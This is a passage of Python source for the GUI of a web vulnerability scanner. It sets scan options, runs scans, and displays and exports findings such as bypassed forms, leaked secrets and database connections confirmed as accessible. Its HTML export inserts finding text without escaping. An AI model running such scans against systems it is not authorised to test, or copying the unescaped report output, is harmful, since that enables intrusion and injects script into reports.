            font=ctk.CTkFont(size=13, weight="bold")
        )
        self.scan_button.pack(fill="x", pady=2)
        
        self.stop_button = ctk.CTkButton(
            buttons_frame,
            text="⏹️ STOP SCAN",
            command=self.stop_scan,
            fg_color="#8b0000",
            hover_color="#5a0000",
            state="disabled",
            height=40
        )
        self.stop_button.pack(fill="x", pady=2)
        
        # Divider
        divider1 = ctk.CTkFrame(self.sidebar_frame, height=2, fg_color="gray30")
        divider1.pack(fill="x", padx=15, pady=10)
        
        # Scan Options
        options_label = ctk.CTkLabel(
            self.sidebar_frame,
            text="⚙️ SCAN OPTIONS",
            font=ctk.CTkFont(weight="bold", size=11),
            text_color="#60a5fa"
        )
        options_label.pack(anchor="w", padx=15, pady=(5, 5))
        
        # Options frame with checkboxes
        options_frame = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        options_frame.pack(fill="x", padx=15, pady=5)
        
        self.option_sqli = ctk.CTkSwitch(options_frame, text="SQLi & XSS Detection", onvalue=True, offvalue=False)
        self.option_sqli.select()
        self.option_sqli.pack(anchor="w", pady=2)
        
        self.option_xxe = ctk.CTkSwitch(options_frame, text="XXE & SSTI Detection", onvalue=True, offvalue=False)
        self.option_xxe.select()
        self.option_xxe.pack(anchor="w", pady=2)
        
        self.option_headers = ctk.CTkSwitch(options_frame, text="Security Headers", onvalue=True, offvalue=False)
        self.option_headers.select()
        self.option_headers.pack(anchor="w", pady=2)
        
        self.option_api = ctk.CTkSwitch(options_frame, text="🔌 API Discovery", onvalue=True, offvalue=False)
        self.option_api.select()
        self.option_api.pack(anchor="w", pady=2)
        
        self.option_db = ctk.CTkSwitch(options_frame, text="🗄️ Database Testing", onvalue=True, offvalue=False)
        self.option_db.select()
        self.option_db.pack(anchor="w", pady=2)
        
        self.option_forms = ctk.CTkSwitch(options_frame, text="🔐 Form Testing", onvalue=True, offvalue=False)
        self.option_forms.select()
        self.option_forms.pack(anchor="w", pady=2)
        
        self.option_cors = ctk.CTkSwitch(options_frame, text="🌐 CORS Analysis", onvalue=True, offvalue=False)
        self.option_cors.select()
        self.option_cors.pack(anchor="w", pady=2)
        
        self.option_ssl = ctk.CTkSwitch(options_frame, text="🔒 SSL/TLS Analysis", onvalue=True, offvalue=False)
        self.option_ssl.select()
        self.option_ssl.pack(anchor="w", pady=2)
        
        self.option_subdomain = ctk.CTkSwitch(options_frame, text="🌐 Subdomain Enum", onvalue=True, offvalue=False)
        self.option_subdomain.select()
        self.option_subdomain.pack(anchor="w", pady=2)
        
        # Divider
        divider2 = ctk.CTkFrame(self.sidebar_frame, height=2, fg_color="gray30")
        divider2.pack(fill="x", padx=15, pady=10)
        
        # Progress Section
        progress_label = ctk.CTkLabel(
            self.sidebar_frame,
            text="📈 SCAN PROGRESS",
            font=ctk.CTkFont(weight="bold", size=11),
            text_color="#60a5fa"
        )
        progress_label.pack(anchor="w", padx=15, pady=(5, 5))
        
        self.progress_bar = ctk.CTkProgressBar(self.sidebar_frame, height=12)
        self.progress_bar.pack(fill="x", padx=15, pady=5)
        self.progress_bar.set(0)
        
        self.status_label = ctk.CTkLabel(
            self.sidebar_frame,
            text="Status: Ready",
            text_color="gray",
            font=ctk.CTkFont(size=10)
        )
        self.status_label.pack(anchor="w", padx=15, pady=5)
        
        # Divider
        divider3 = ctk.CTkFrame(self.sidebar_frame, height=2, fg_color="gray30")
        divider3.pack(fill="x", padx=15, pady=10)
        
        # Export Section
        export_label = ctk.CTkLabel(
            self.sidebar_frame,
            text="📤 EXPORT REPORT",
            font=ctk.CTkFont(weight="bold", size=11),
            text_color="#60a5fa"
        )
        export_label.pack(anchor="w", padx=15, pady=(5, 5))
        
        export_btn_frame = ctk.CTkFrame(self.sidebar_frame, fg_color="transparent")
        export_btn_frame.pack(fill="x", padx=15, pady=(5, 20))
        
        ctk.CTkButton(
            export_btn_frame,
            text="📄 Export JSON",
            command=self.export_json,
            height=35
        ).pack(fill="x", pady=2)
        
        ctk.CTkButton(
            export_btn_frame,
            text="📊 Export CSV",
            command=self.export_csv,
            height=35
        ).pack(fill="x", pady=2)
        
        ctk.CTkButton(
            export_btn_frame,
            text="📑 Export HTML Report",
            command=self.export_html,
            height=35
        ).pack(fill="x", pady=2)
        
        # Update scroll region after all widgets are added
        self.sidebar_frame.update_idletasks()
        self.sidebar_canvas.configure(scrollregion=self.sidebar_canvas.bbox("all"))

    def _setup_tabs(self):
        """Setup main content tabs"""
        # Main content area
        self.main_content = ctk.CTkTabview(
            self,
            corner_radius=10,
            fg_color="#2b2b2b"
        )
        self.main_content.pack(side="left", fill="both", expand=True, padx=15, pady=15)
        
        # Create tabs
        self.tab_log = self.main_content.add("📋 Scan Log")
        self.tab_vulns = self.main_content.add("⚠️ Vulnerabilities")
        self.tab_leaks = self.main_content.add("💾 Data Leaks")
        self.tab_forms = self.main_content.add("🔐 Forms & Auth")
        self.tab_apis = self.main_content.add("🔌 API Endpoints")
        self.tab_databases = self.main_content.add("🗄️ Databases")
        self.tab_links = self.main_content.add("🔗 Discovery")
        self.tab_summary = self.main_content.add("📊 Summary")
        
        # Log tab
        log_container = ctk.CTkFrame(self.tab_log, fg_color="transparent")
        log_container.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.log_output = ctk.CTkTextbox(
            log_container,
            font=ctk.CTkFont(family="Consolas", size=10),
            wrap="word"
        )
        self.log_output.pack(fill="both", expand=True)
        
        # Create scrollable frames for each tab
        self.vuln_frame = ctk.CTkScrollableFrame(self.tab_vulns)
        self.vuln_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.leaks_frame = ctk.CTkScrollableFrame(self.tab_leaks)
        self.leaks_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.forms_frame = ctk.CTkScrollableFrame(self.tab_forms)
        self.forms_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.apis_frame = ctk.CTkScrollableFrame(self.tab_apis)
        self.apis_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.databases_frame = ctk.CTkScrollableFrame(self.tab_databases)
        self.databases_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        self.links_frame = ctk.CTkScrollableFrame(self.tab_links)
        self.links_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        # Summary tab with text widget
        self.summary_frame = ctk.CTkFrame(self.tab_summary, fg_color="transparent")
        self.summary_frame.pack(fill="both", expand=True, padx=10, pady=10)
        
        summary_title = ctk.CTkLabel(
            self.summary_frame,
            text="📊 SCAN SUMMARY",
            font=ctk.CTkFont(size=16, weight="bold"),
            text_color="#60a5fa"
        )
        summary_title.pack(anchor="w", pady=(0, 10))
        
        self.summary_text = ctk.CTkTextbox(
            self.summary_frame,
            font=ctk.CTkFont(family="Consolas", size=11)
        )
        self.summary_text.pack(fill="both", expand=True, pady=10)

    def _update_depth_label(self, value):
        """Update depth slider label"""
        self.depth_label.configure(text=f"Depth: {int(float(value))}")

    def log_message(self, message: str):
        """Thread-safe logging to GUI"""
        self.after(0, lambda: self._insert_log(message))

    def _insert_log(self, message: str):
        """Insert log message into text widget"""
        self.log_output.insert("end", message + "\n")
        self.log_output.see("end")

    def start_scan(self):
        """Start security scan"""
        url = self.url_entry.get().strip()
        if not url:
            messagebox.showerror("Error", "Please enter a target URL")
            return

        # Ensure URL has proper scheme
        if not url.startswith(('http://', 'https://')):
            url = 'https://' + url

        # Clear previous results
        self._clear_all_tabs()
        self.log_output.delete("0.0", "end")

        # Reset auditor
        self.auditor = SecurityAuditor()
        self.auditor.callback = self.log_message
        self.auditor.stop_scan = False

        # Update UI state
        self.scan_button.configure(state="disabled")
        self.stop_button.configure(state="normal")
        self.is_scanning = True
        self.progress_bar.set(0)
        self.status_label.configure(text="Status: SCANNING...", text_color="#4ade80")

        # Start scan in background thread
        depth = int(float(self.depth_slider.get()))
        threading.Thread(
            target=self._run_scan,
            args=(url, depth),
            daemon=True
        ).start()

    def _run_scan(self, url: str, depth: int):
        """Run scan in background thread"""
        try:
            self.auditor.deep_scan(
                url,
                depth=depth,
                test_forms=self.option_forms.get(),
                test_databases=self.option_db.get()
            )
            self.after(0, self._display_results)
        except Exception as e:
            self.log_message(f"❌ Critical Error: {str(e)}")
        finally:
            self.after(0, self._scan_complete)

    def _clear_all_tabs(self):
        """Clear all tab contents"""
        for widget in self.vuln_frame.winfo_children():
            widget.destroy()
        for widget in self.leaks_frame.winfo_children():
            widget.destroy()
        for widget in self.forms_frame.winfo_children():
            widget.destroy()
        for widget in self.apis_frame.winfo_children():
            widget.destroy()
        for widget in self.databases_frame.winfo_children():
            widget.destroy()
        for widget in self.links_frame.winfo_children():
            widget.destroy()
        self.summary_text.delete("0.0", "end")

    def _display_results(self):
        """Display all scan results in their respective tabs"""
        self.progress_bar.set(0.3)

        # Display vulnerabilities
        severity_colors = {
            'critical': '#ff0000',
            'high': '#ff6b6b',
            'medium': '#ffb347',
            'low': '#ffff99',
            'info': '#87ceeb'
        }

        for vuln in self.auditor.vulnerabilities:
            self._add_vulnerability_card(vuln, severity_colors.get(vuln.severity, 'white'))
        
        self.progress_bar.set(0.5)

        # Display data leaks
        for leak_type, leaks in self.auditor.leaks.items():
            if leaks:
                leaks_text = f"Type: {leak_type.upper()}\n"
                leaks_text += f"Instances found: {len(leaks)}\n\n"
                leaks_text += "Examples:\n"
                for leak in leaks[:5]:
                    leaks_text += f"  • {leak.value[:60]}...\n"
                    leaks_text += f"    Source: {leak.source[:50]}\n"
                self._add_info_card(self.leaks_frame, f"💾 {leak_type.upper()}", leaks_text, "#ff6b6b")

        self.progress_bar.set(0.6)

        # Display forms
        for form in self.auditor.forms[:15]:
            form_status = "🚨 VULNERABLE" if form.vulnerable else "✅ NORMAL"
            bypass_status = " | 🔓 BYPASS SUCCESSFUL" if form.bypass_successful else ""
            csrf_status = "✅ CSRF Protected" if form.has_csrf else "❌ NO CSRF"
            
            text = f"Method: {form.method}\n"
            text += f"Action: {form.action_url}\n"
            text += f"CSRF: {csrf_status}\n"
            text += f"Status: {form_status}{bypass_status}\n\n"
            text += f"Fields ({len(form.fields)}):\n"
            for field in form.fields[:8]:
                text += f"  • {field['name']} ({field['type']})"
                if field.get('required'):
                    text += " [REQUIRED]"
                text += "\n"
            
            color = "#ff0000" if form.vulnerable or form.bypass_successful else "#4ade80"
            self._add_info_card(self.forms_frame, f"🔐 {form.method} {form.url[:40]}", text, color)

        self.progress_bar.set(0.7)

        # Display APIs
        for endpoint in self.auditor.endpoints[:30]:
            method_color = {
                'GET': '#4ade80', 'POST': '#60a5fa', 'PUT': '#fbbf24',
                'DELETE': '#f87171', 'PATCH': '#c084fc', 'LOAD': '#94a3b8'
            }.get(endpoint.method.upper(), 'white')

            text = f"Method: {endpoint.method}\n"
            text += f"URL: {endpoint.url}\n"
            if endpoint.parameters:
                text += f"Parameters: {len(endpoint.parameters)}\n"
            if endpoint.requires_auth:
                text += "🔒 Requires Authentication\n"
            if endpoint.has_rate_limit:
                text += "⚡ Has Rate Limiting\n"

            self._add_info_card(self.apis_frame, f"🔌 {endpoint.method} Endpoint", text, method_color)

        self.progress_bar.set(0.8)

        # Display databases
        for db in self.auditor.databases:
            valid_status = "✅ VALID & ACCESSIBLE" if db.valid else "❌ Connection Failed"
            table_info = f" ({db.table_count} tables)" if db.valid else ""
            
            text = f"Type: {db.type}\n"
            text += f"Host: {db.host}:{db.port}\n"
            text += f"Database: {db.database}\n"
            text += f"User: {db.user}\n"
            text += f"Password: {'***' if db.password else 'N/A'}\n"
            text += f"Status: {valid_status}{table_info}\n"
            if db.tables:
                text += f"\nTables: {', '.join(db.tables[:10])}"
            
            color = "#ff0000" if db.valid else "#ffb347"
            self._add_info_card(self.databases_frame, f"🗄️ {db.type} @ {db.host}", text, color)

        # Display discovery results
        discovery_text = f"📊 URLs Crawled: {len(self.auditor.scanned_urls)}\n\n"
        discovery_text += "🌐 Discovered Links:\n"
        for link in sorted(list(self.auditor.links))[:30]:
            discovery_text += f"  • {link}\n"
        
        discovery_text += "\n🌍 Subdomains:\n"
        for subdomain in sorted(list(self.auditor.subdomains))[:20]:
            discovery_text += f"  • {subdomain}\n"
        
        discovery_text += "\n📁 Directories:\n"
        for directory in sorted(list(self.auditor.directories))[:20]:
            discovery_text += f"  • {directory}\n"

        self._add_info_card(self.links_frame, "🔗 Discovery Results", discovery_text, "#60a5fa")

        self.progress_bar.set(0.9)

        # Generate and display summary
        self._display_summary()

        self.progress_bar.set(1.0)

    def _add_vulnerability_card(self, vuln: Vulnerability, color: str):
        """Add vulnerability card with detailed information"""
        frame = ctk.CTkFrame(self.vuln_frame, border_color=color, border_width=2)
        frame.pack(fill="x", padx=5, pady=5, ipady=5)

        # Header with severity
        header_frame = ctk.CTkFrame(frame, fg_color="transparent")
        header_frame.pack(fill="x", padx=10, pady=(5, 0))

        severity_label = ctk.CTkLabel(
            header_frame,
            text=f"[{vuln.severity.upper()}]",
            font=ctk.CTkFont(weight="bold", size=12),
            text_color=color
        )
        severity_label.pack(side="left")

        title_label = ctk.CTkLabel(
            header_frame,
            text=vuln.title,
            font=ctk.CTkFont(weight="bold", size=11),
            wraplength=500
        )
        title_label.pack(side="left", padx=(10, 0))

        # Type and CWE
        meta_frame = ctk.CTkFrame(frame, fg_color="transparent")
        meta_frame.pack(fill="x", padx=10, pady=2)

        ctk.CTkLabel(
            meta_frame,
            text=f"Type: {vuln.type}",
            font=ctk.CTkFont(size=9),
            text_color="gray"
        ).pack(side="left")

        if vuln.cwe_id:
            ctk.CTkLabel(
                meta_frame,
                text=f"  |  {vuln.cwe_id}",
                font=ctk.CTkFont(size=9),
                text_color="#60a5fa"
            ).pack(side="left")

        if vuln.cvss_score > 0:
            ctk.CTkLabel(
                meta_frame,
                text=f"  |  CVSS: {vuln.cvss_score}",
                font=ctk.CTkFont(size=9),
                text_color="#fbbf24"
            ).pack(side="left")

        # Description
        desc_label = ctk.CTkLabel(
            frame,
            text=vuln.description[:200],
            font=ctk.CTkFont(size=9),
            text_color="lightgray",
            wraplength=550,
            justify="left"
        )
        desc_label.pack(anchor="w", padx=10, pady=2)

        # Source
        ctk.CTkLabel(
            frame,
            text=f"Source: {vuln.source[:60]}",
            font=ctk.CTkFont(size=8),
            text_color="gray"
        ).pack(anchor="w", padx=10, pady=2)

        # Remediation
        if vuln.remediation:
            ctk.CTkLabel(
                frame,
                text=f"Fix: {vuln.remediation[:100]}...",
                font=ctk.CTkFont(size=8),
                text_color="#4ade80",
                wraplength=550,
                justify="left"
            ).pack(anchor="w", padx=10, pady=(0, 5))

    def _add_info_card(self, parent, title: str, content: str, color: str = "#60a5fa"):
        """Add generic info card"""
        frame = ctk.CTkFrame(parent, border_color=color, border_width=1)
        frame.pack(fill="x", padx=5, pady=5, ipady=5)

        title_label = ctk.CTkLabel(
            frame,
            text=title,
            font=ctk.CTkFont(weight="bold", size=10),
            text_color=color,
            wraplength=500,
            justify="left"
        )
        title_label.pack(anchor="w", padx=10, pady=(5, 2))

        content_text = ctk.CTkTextbox(
            frame,
            height=80,
            font=ctk.CTkFont(size=9),
            border_width=0
        )
        content_text.insert("0.0", str(content)[:600])
        content_text.configure(state="disabled", wrap="word")
        content_text.pack(fill="x", padx=10, pady=5)

    def _display_summary(self):
        """Display summary statistics"""
        duration = self.auditor.stats.end_time - self.auditor.stats.start_time

        severity_counts = {
            'critical': sum(1 for v in self.auditor.vulnerabilities if v.severity == 'critical'),
            'high': sum(1 for v in self.auditor.vulnerabilities if v.severity == 'high'),
            'medium': sum(1 for v in self.auditor.vulnerabilities if v.severity == 'medium'),
            'low': sum(1 for v in self.auditor.vulnerabilities if v.severity == 'low'),
            'info': sum(1 for v in self.auditor.vulnerabilities if v.severity == 'info'),
        }

        vuln_types = {}
        for v in self.auditor.vulnerabilities:
            vuln_types[v.type] = vuln_types.get(v.type, 0) + 1

        summary = f"""
╔══════════════════════════════════════════════════════════════════════════╗
║                         DEEP SECURITY AUDIT COMPLETE                      ║
╠══════════════════════════════════════════════════════════════════════════╣
║ TIMING STATISTICS                                                         ║
╠══════════════════════════════════════════════════════════════════════════╣
║ Scan Duration:          {duration:.1f} seconds
║ URLs Scanned:           {len(self.auditor.scanned_urls)}
║ Requests Sent:          {self.auditor.stats.requests_sent}
║ Data Received:           {self.auditor.stats.bytes_received / 1024:.1f} KB
║ Errors:                 {self.auditor.stats.errors}
╠══════════════════════════════════════════════════════════════════════════╣
║ VULNERABILITIES BY SEVERITY                                               ║
╠══════════════════════════════════════════════════════════════════════════╣
║ 🚨 CRITICAL:            {severity_counts['critical']:3d}   (Immediate action required)
║ 🔴 HIGH:                {severity_counts['high']:3d}   (Address within 24-48 hours)
║ 🟡 MEDIUM:              {severity_counts['medium']:3d}   (Address within 1 week)
║ 🟢 LOW:                 {severity_counts['low']:3d}   (Consider addressing)
║ 🔵 INFO:                {severity_counts['info']:3d}   (Informational)
╠══════════════════════════════════════════════════════════════════════════╣
║ TOTAL VULNERABILITIES:  {len(self.auditor.vulnerabilities):3d}
╠══════════════════════════════════════════════════════════════════════════╣
║ VULNERABILITIES BY TYPE                                                   ║
╠══════════════════════════════════════════════════════════════════════════╣"""

        for vuln_type, count in sorted(vuln_types.items(), key=lambda x: x[1], reverse=True):
            summary += f"\n║   {vuln_type:<40} {count:>4}"

        summary += f"""
╠══════════════════════════════════════════════════════════════════════════╣
║ OTHER FINDINGS                                                            ║
╠══════════════════════════════════════════════════════════════════════════╣
║ 💾 Sensitive Data Leaks:  {sum(len(v) for v in self.auditor.leaks.values()):3d}
║ 🔐 Forms Discovered:       {len(self.auditor.forms):3d}
║    └─ Vulnerable Forms:   {sum(1 for f in self.auditor.forms if f.vulnerable or f.bypass_successful):3d}
║ 🔌 API Endpoints:          {len(self.auditor.endpoints):3d}
║ 🗄️ Databases Found:        {len(self.auditor.databases):3d}
║    └─ Valid Connections:  {sum(1 for db in self.auditor.databases if db.valid):3d}
║ 🌐 Subdomains:             {len(self.auditor.subdomains):3d}
║ 📁 Directories:             {len(self.auditor.directories):3d}
║ 🔗 URLs Discovered:        {len(self.auditor.links):3d}
╠══════════════════════════════════════════════════════════════════════════╣
║ RISK SCORE: {self._calculate_risk_score(severity_counts):.1f}/100
╚══════════════════════════════════════════════════════════════════════════╝
"""

        self.summary_text.insert("0.0", summary)

    def _calculate_risk_score(self, severity_counts: Dict) -> float:
        """Calculate overall risk score"""
        weights = {
            'critical': 25,
            'high': 15,
            'medium': 8,
            'low': 3,
            'info': 0.5
        }
        
        total = sum(severity_counts.get(sev, 0) * weight for sev, weight in weights.items())
        return min(total, 100)

    def stop_scan(self):
        """Stop ongoing scan"""
        self.auditor.stop_scan = True
        self.log_message("⏹️ Scan stopped by user")
        self._scan_complete()

    def _scan_complete(self):
        """Update UI after scan completes"""
        self.scan_button.configure(state="normal")
        self.stop_button.configure(state="disabled")
        self.is_scanning = False

        critical = sum(1 for v in self.auditor.vulnerabilities if v.severity == 'critical')
        if critical > 0:
            self.status_label.configure(text=f"⚠️ COMPLETE - {critical} CRITICAL!", text_color="#ff0000")
        else:
            self.status_label.configure(text="Status: COMPLETE ✅", text_color="#4ade80")

        messagebox.showinfo("Scan Complete", "Security scan has finished. Review results in the tabs above.")

    def export_json(self):
        """Export results as JSON"""
        file_path = filedialog.asksaveasfilename(
            defaultextension=".json",
            filetypes=[("JSON", "*.json")]
        )
        if not file_path:
            return

        report = {
            "scan_metadata": {
                "timestamp": datetime.now().isoformat(),
                "target_url": self.url_entry.get(),
                "scan_duration_seconds": self.auditor.stats.end_time - self.auditor.stats.start_time,
                "version": "2.0"
            },
            "vulnerabilities": [
                {
                    "type": v.type,
                    "severity": v.severity,
                    "title": v.title,
                    "description": v.description,
                    "remediation": v.remediation,
                    "source": v.source,
                    "cwe_id": v.cwe_id,
                    "cvss_score": v.cvss_score,
                    "payload": v.payload
                }
                for v in self.auditor.vulnerabilities
            ],
            "data_leaks": {
                leak_type: [
                    {"value": leak.value, "source": leak.source, "context": leak.context}
                    for leak in leaks
                ]
                for leak_type, leaks in self.auditor.leaks.items()
            },
            "forms": [
                {
                    "url": f.url,
                    "method": f.method,
                    "action_url": f.action_url,
                    "fields": f.fields,
                    "csrf_protected": f.has_csrf,
                    "vulnerable": f.vulnerable,
                    "bypass_successful": f.bypass_successful
                }
                for f in self.auditor.forms
            ],
            "api_endpoints": [
                {
                    "url": e.url,
                    "method": e.method,
                    "requires_auth": e.requires_auth,
                    "has_rate_limit": e.has_rate_limit
                }
                for e in self.auditor.endpoints
            ],
            "databases": [
                {
                    "type": db.type,
                    "host": db.host,
                    "port": db.port,
                    "database": db.database,
                    "user": db.user,
                    "password_exposed": bool(db.password),
                    "valid": db.valid,
                    "table_count": db.table_count,
                    "tables": db.tables,
                    "source": db.source
                }
                for db in self.auditor.databases
            ],
            "discovery": {
                "urls_scanned": list(self.auditor.scanned_urls),
                "links_found": list(self.auditor.links),
                "subdomains": list(self.auditor.subdomains),
                "directories": list(self.auditor.directories)
            },
            "statistics": {
                "total_vulnerabilities": len(self.auditor.vulnerabilities),
                "by_severity": {
                    "critical": sum(1 for v in self.auditor.vulnerabilities if v.severity == 'critical'),
                    "high": sum(1 for v in self.auditor.vulnerabilities if v.severity == 'high'),
                    "medium": sum(1 for v in self.auditor.vulnerabilities if v.severity == 'medium'),
                    "low": sum(1 for v in self.auditor.vulnerabilities if v.severity == 'low')
                },
                "total_leaks": sum(len(v) for v in self.auditor.leaks.values()),
                "total_forms": len(self.auditor.forms),
                "vulnerable_forms": sum(1 for f in self.auditor.forms if f.vulnerable or f.bypass_successful),
                "total_endpoints": len(self.auditor.endpoints),
                "total_databases": len(self.auditor.databases),
                "valid_databases": sum(1 for db in self.auditor.databases if db.valid)
            }
        }

        try:
            with open(file_path, 'w', encoding='utf-8') as f:
                json.dump(report, f, indent=2, ensure_ascii=False)
            messagebox.showinfo("Success", f"JSON report exported to:\n{file_path}")
        except Exception as e:
            messagebox.showerror("Export Error", f"Failed to export JSON:\n{str(e)}")

    def export_csv(self):
        """Export vulnerabilities as CSV"""
        file_path = filedialog.asksaveasfilename(
            defaultextension=".csv",
            filetypes=[("CSV", "*.csv")]
        )
        if not file_path:
            return

        df = pd.DataFrame([
            {
                "Type": v.type,
                "Severity": v.severity,
                "Title": v.title,
                "Description": v.description,
                "Remediation": v.remediation,
                "Source": v.source,
                "CWE_ID": v.cwe_id,
                "CVSS_Score": v.cvss_score,
                "Payload": v.payload
            }
            for v in self.auditor.vulnerabilities
        ])

        try:
            df.to_csv(file_path, index=False, encoding='utf-8')
            messagebox.showinfo("Success", f"CSV report exported to:\n{file_path}")
        except Exception as e:
            messagebox.showerror("Export Error", f"Failed to export CSV:\n{str(e)}")

    def export_html(self):
        """Export comprehensive HTML report"""
        file_path = filedialog.asksaveasfilename(
            defaultextension=".html",
            filetypes=[("HTML", "*.html")]
        )
        if not file_path:
            return

        html_content = f"""<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Security Audit Report - {datetime.now().strftime('%Y-%m-%d %H:%M')}</title>
    <style>
        * {{ margin: 0; padding: 0; box-sizing: border-box; }}
        body {{ font-family: 'Segoe UI', Arial, sans-serif; background: #1a1a2e; color: #eee; padding: 20px; }}
        .container {{ max-width: 1400px; margin: 0 auto; }}
        .header {{ background: linear-gradient(135deg, #1f538d, #14375e); padding: 30px; border-radius: 10px; margin-bottom: 30px; text-align: center; }}
        .header h1 {{ color: #4ade80; margin-bottom: 10px; }}
        .summary {{ display: grid; grid-template-columns: repeat(auto-fit, minmax(200px, 1fr)); gap: 15px; margin-bottom: 30px; }}
        .stat-card {{ background: #2b2b2b; padding: 20px; border-radius: 8px; text-align: center; }}
        .stat-number {{ font-size: 2.5em; font-weight: bold; }}
        .stat-label {{ color: #aaa; margin-top: 5px; }}
        .section {{ background: #2b2b2b; border-radius: 10px; padding: 20px; margin-bottom: 20px; }}
        .section h2 {{ color: #60a5fa; margin-bottom: 15px; border-bottom: 1px solid #444; }}
        .vuln-card {{ background: #1a1a1a; border-radius: 8px; padding: 15px; margin-bottom: 15px; border-left: 4px solid #666; }}
        .vuln-card.critical {{ border-left-color: #ff0000; }}
        .vuln-card.high {{ border-left-color: #ff6b6b; }}
        .vuln-card.medium {{ border-left-color: #ffb347; }}
        .severity-badge {{ padding: 3px 10px; border-radius: 3px; font-size: 12px; font-weight: bold; }}
        .severity-badge.critical {{ background: #ff0000; color: white; }}
        .severity-badge.high {{ background: #ff6b6b; color: black; }}
        table {{ width: 100%; border-collapse: collapse; }}
        th, td {{ text-align: left; padding: 12px; border-bottom: 1px solid #444; }}
        th {{ background: #1a1a1a; color: #60a5fa; }}
        a {{ color: #60a5fa; }}
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🛡️ Security Audit Report</h1>
            <p>Generated: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}</p>
            <p>Target: {self.url_entry.get()}</p>
        </div>
        <div class="summary">
            <div class="stat-card"><div class="stat-number">{sum(1 for v in self.auditor.vulnerabilities if v.severity == 'critical')}</div><div class="stat-label">Critical</div></div>
            <div class="stat-card"><div class="stat-number">{sum(1 for v in self.auditor.vulnerabilities if v.severity == 'high')}</div><div class="stat-label">High</div></div>
            <div class="stat-card"><div class="stat-number">{sum(1 for v in self.auditor.vulnerabilities if v.severity == 'medium')}</div><div class="stat-label">Medium</div></div>
            <div class="stat-card"><div class="stat-number">{sum(1 for v in self.auditor.vulnerabilities if v.severity == 'low')}</div><div class="stat-label">Low</div></div>
        </div>
        <div class="section">
            <h2>🚨 Vulnerabilities ({len(self.auditor.vulnerabilities)})</h2>
"""

        for vuln in self.auditor.vulnerabilities:
            html_content += f"""
            <div class="vuln-card {vuln.severity}">
                <span class="severity-badge {vuln.severity}">{vuln.severity}</span>
                <strong>{vuln.title}</strong><br>
                Type: {vuln.type} | CWE: {vuln.cwe_id or 'N/A'}<br>
                {vuln.description}<br>
                <a href="{vuln.source}">{vuln.source[:80]}</a>
            </div>
"""

        html_content += """
        </div>
        <div class="footer"><p>Generated by Deep Security Auditor Pro v2.0</p></div>
    </div>
</body>
</html>
"""

        try:
            with open(file_path, 'w', encoding='utf-8') as f:
                f.write(html_content)
            messagebox.showinfo("Success", f"HTML report exported to:\n{file_path}")
        except Exception as e:
            messagebox.showerror("Export Error", f"Failed to export HTML:\n{str(e)}")


if __name__ == "__main__":
    app = DataInspectorApp()
    app.mainloop()

   